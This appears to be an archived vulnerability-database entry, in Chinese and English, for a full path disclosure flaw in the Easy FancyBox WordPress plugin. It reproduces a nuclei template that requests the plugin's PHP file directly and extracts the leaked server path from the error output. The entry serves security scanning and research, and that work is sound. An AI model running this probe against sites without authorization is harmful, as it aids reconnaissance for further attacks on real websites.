---
title: 'wp-easy-fancybox-fpd: Easy FancyBox - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Easy FancyBox
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-easy-fancybox-fpd.yaml
biupoc_url: https://poc.biu.life/ti/XCZHLFdkb8Y-eMiDNi4H_dxz-ON7JZ0R5sULtWyDuDK_zA6ZXhr0CrXQJKrMmdIUsouD-6y3Q6XDn5yRy9SYjdmB-cnO-OR-0wkhtY_g
references:
- https://pentest-tools.com/vulnerabilities-exploits/easy-fancybox-full-path-disclosure_28538
- https://s4e.io/tools/easy-fancybox-full-path-disclosure-scanner
- https://wordpress.org/plugins/easy-fancybox/
- https://firelightwp.com/wordpress-lightbox-docs/troubleshooting-easy-fancybox/
---

# wp-easy-fancybox-fpd: Easy FancyBox - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XCZHLFdkb8Y-eMiDNi4H_dxz-ON7JZ0R5sULtWyDuDK_zA6ZXhr0CrXQJKrMmdIUsouD-6y3Q6XDn5yRy9SYjdmB-cnO-OR-0wkhtY_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Easy FancyBox
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Easy FancyBox WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-easy-fancybox-fpd

info:
  name: Easy FancyBox - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Easy FancyBox WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/easy-fancybox/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/easy-fancybox/"
  tags: debug,wordpress,wp,wp-plugin,easy-fancybox,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/easy-fancybox/easy-fancybox.php"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "wp-content/plugins/easy-fancybox/easy-fancybox.php")'
        condition: and

    extractors:
      - type: regex
        name: disclosed-path
        group: 0
        regex:
          - '([A-Za-z]:\\[^\s<>"]+|/[^\s<>"]+)wp-content/plugins/easy-fancybox/easy-fancybox\.php'
# digest: 490a004630440220766db5056680f2efa75f73835167bf141b132142000fcd18cc8e9301b9a51a9202206d90ef77444d739bfcbe20a70a23f9c821ab7c2fcbd9fd94f88dcc336cb11cc2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-easy-fancybox-fpd-easy-fancybox-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-easy-fancybox-fpd-easy-fancybox-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-easy-fancybox-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/easy-fancybox-full-path-disclosure_28538
- https://s4e.io/tools/easy-fancybox-full-path-disclosure-scanner
- https://wordpress.org/plugins/easy-fancybox/
- https://firelightwp.com/wordpress-lightbox-docs/troubleshooting-easy-fancybox/
